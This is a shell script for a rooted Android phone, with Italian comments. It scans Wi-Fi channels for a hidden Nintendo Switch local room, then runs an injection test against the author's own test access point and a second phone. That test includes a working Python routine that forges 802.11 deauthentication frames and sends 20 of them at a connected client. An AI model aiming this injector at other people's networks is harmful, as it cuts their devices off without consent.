#!/bin/sh
# T7: cattura stanza Switch (scan giusto) + T8: injection test (deauth via monitor)
# Termux: sudo sh script4.sh   — serve python (pkg install python) e un secondo telefono
echo "== T7: stanza Switch reale (hosta la Direct Corner PRIMA di lanciare!) =="
svc wifi enable; sleep 4
for CH in 1 6 11; do
  FREQ=$((2412 + (CH - 1) * 5))
  echo "-- scan passiva canale $CH --"
  iw dev wlan0 scan trigger freq $FREQ duration 300 passive 2>&1 | head -1
  sleep 2
  iw dev wlan0 scan dump -u > /sdcard/scan-ch$CH.txt 2>&1
  echo "   reti viste sul dump: $(grep -c 'freq:' /sdcard/scan-ch$CH.txt)"
  grep -B2 -A12 "SSID: " /sdcard/scan-ch$CH.txt | grep -A12 -B2 "RSN\|WPA" | head -20
done
echo "-- BSS con SSID nascosto (la stanza e' hidden): cerca RSN/CCMP senza SSID --"
grep -A16 "SSID: $" /sdcard/scan-ch*.txt 2>/dev/null | head -40 || echo "(nessun hidden nei dump)"
echo "(dump completi salvati in /sdcard/scan-ch1/6/11.txt — mandameli TUTTI)"

echo "== T8: injection test =="
echo "(dai per scontato: pkg install python; il secondo telefono si colleghera' a TestLDN)"
svc wifi disable; sleep 2
cat > /data/local/tmp/ap.conf <<EOF
interface=wlan0
driver=nl80211
ssid=TestLDN
channel=6
hw_mode=g
wpa=2
wpa_passphrase=testtest123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
EOF
ip link set wlan0 down
ip link set wlan0 up
su -c 'LD_LIBRARY_PATH=/vendor/lib64:/vendor/lib64/hw /vendor/bin/hw/hostapd -dd /data/local/tmp/ap.conf' >/data/local/tmp/hostapd.log 2>&1 &
sleep 7
echo "-- AP attivo (TestLDN, WPA2, pass testtest123): COLLEGATI col secondo telefono --"
sleep 20
APMAC=$(cat /sys/class/net/wlan0/address | tr -d ':')
echo "AP MAC: $APMAC"
echo "-- client connessi --"
iw dev wlan0 station dump | grep -E "Station|signal" || echo "(nessun client: attendi che il telefono si riconnetta e rilancia da qui)"
CLIENT=$(iw dev wlan0 station dump | grep -oE "[0-9a-f]{2}(:[0-9a-f]{2}){5}" | head -1 | tr -d ':')
echo "client target: $CLIENT"
ip link set p2p0 down
iw dev p2p0 set type monitor
ip link set p2p0 up
cat > /data/local/tmp/inject.py <<'EOF'
import socket, struct, sys, binascii
bssid = binascii.unhexlify(sys.argv[1])
client = binascii.unhexlify(sys.argv[2])
fc = 0x00C0  # deauth
frame = struct.pack("<H", fc) + b"\x00\x00" + client + bssid + bssid + b"\x00\x00" + struct.pack("<H", 3)
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s.bind(("p2p0", 0))
for i in range(20):
    s.send(frame)
print("inviati 20 deauth verso", sys.argv[2], "dal MAC AP", sys.argv[1])
EOF
python /data/local/tmp/inject.py $APMAC $CLIENT
echo ">>> GUARDA IL SECONDO TELEFONO: si e' disconnesso da TestLDN? <<<"
sleep 5
su -c 'pkill hostapd'
ip link set p2p0 down
iw dev p2p0 set type managed
ip link set p2p0 up
ip link set wlan0 down; iw dev wlan0 set type managed 2>/dev/null; ip link set wlan0 up
svc wifi enable
echo "fatto — dimmi: (1) l'altro telefono si e' disconnesso? (2) dump T7 delle stanze"
